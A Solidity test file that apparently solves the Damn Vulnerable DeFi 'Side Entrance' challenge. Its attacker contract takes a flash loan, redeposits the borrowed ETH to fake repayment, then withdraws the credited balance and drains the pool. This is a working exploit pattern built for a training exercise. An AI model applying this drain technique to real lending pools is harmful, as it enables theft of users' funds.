// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {SideEntranceLenderPool} from "../src/SideEntranceLenderPool.sol";

// Attacker contract with receive() and execute() as required
contract SideEntranceAttacker {
    SideEntranceLenderPool public pool;
    address public recovery;

    constructor(address _pool, address _recovery) {
        pool = SideEntranceLenderPool(_pool);
        recovery = _recovery;
    }

    // Required by IFlashLoanEtherReceiver
    function execute() external payable {
        // Deposit the borrowed funds back into the pool to fake repayment
        pool.deposit{value: msg.value}();
    }

    function attack() external {
        // 1. Trigger flash loan. The pool will send 1000 ETH to this contract.
        // 2. Inside execute(), we deposit the ETH back. Our balance is credited.
        pool.flashLoan(address(pool).balance);

        // 3. Withdraw the credited amount to the recovery address.
        pool.withdraw();

        // 4. Send the stolen ETH to the recovery address
        (bool success, ) = recovery.call{value: address(this).balance}("");
        require(success, "Transfer to recovery failed");
    }

    receive() external payable {}
}

contract SideEntranceChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant ETHER_IN_POOL = 1000e18;
    uint256 constant PLAYER_INITIAL_ETH_BALANCE = 1e18;

    SideEntranceLenderPool pool;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);
        pool = new SideEntranceLenderPool();
        pool.deposit{value: ETHER_IN_POOL}();
        vm.deal(player, PLAYER_INITIAL_ETH_BALANCE);
        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(address(pool).balance, ETHER_IN_POOL);
        assertEq(player.balance, PLAYER_INITIAL_ETH_BALANCE);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_sideEntrance() public checkSolvedByPlayer {
        // Deploy attacker contract from player's address
        SideEntranceAttacker attacker = new SideEntranceAttacker(address(pool), recovery);
        
        // Execute the attack
        attacker.attack();
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        assertEq(address(pool).balance, 0, "Pool still has ETH");
        assertEq(recovery.balance, ETHER_IN_POOL, "Not enough ETH in recovery account");
    }
}
